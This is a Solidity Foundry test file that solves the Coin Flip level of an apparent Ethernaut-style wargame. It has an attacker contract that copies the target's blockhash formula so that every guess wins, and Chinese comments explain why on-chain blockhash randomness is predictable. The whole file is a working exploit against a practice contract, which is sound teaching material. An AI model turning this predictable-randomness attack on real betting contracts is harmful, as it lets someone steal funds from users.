// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {CoinFlipFactory} from "../src/levels/CoinFlipFactory.sol";
import {CoinFlip} from "../src/levels/CoinFlip.sol";

// 攻击者：把 CoinFlip 的"随机数"公式抄一遍——不猜，算
contract CoinFlipAttacker {
    uint256 constant FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
    CoinFlip public target;

    constructor(CoinFlip _target) {
        target = _target;
    }

    function attack() public {
        uint256 blockValue = uint256(blockhash(block.number - 1));
        bool side = blockValue / FACTOR == 1; // 与 CoinFlip 完全相同的公式
        target.flip(side); // 同一交易同一区块 → 结果必然一致
    }
}

// Level 3: Coin Flip
// 链上没有随机数：blockhash 公开且确定，攻击合约在同一个区块里算出答案
contract Level03_CoinFlip_Test is Test {
    address public player = makeAddr("player");
    CoinFlipFactory public factory;
    CoinFlip public instance;
    CoinFlipAttacker public attacker;

    function setUp() public {
        factory = new CoinFlipFactory();
        instance = CoinFlip(factory.createInstance(player));
        attacker = new CoinFlipAttacker(instance);
    }

    function test_Solve() public {
        // lastHash 只防同区块连赌；每个区块攻击一次即可
        for (uint256 i = 0; i < 10; i++) {
            vm.roll(block.number + 1); // 模拟新区块
            attacker.attack();
        }

        assertGe(instance.consecutiveWins(), 10, "not enough consecutive wins");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 3 not cleared"
        );
    }
}
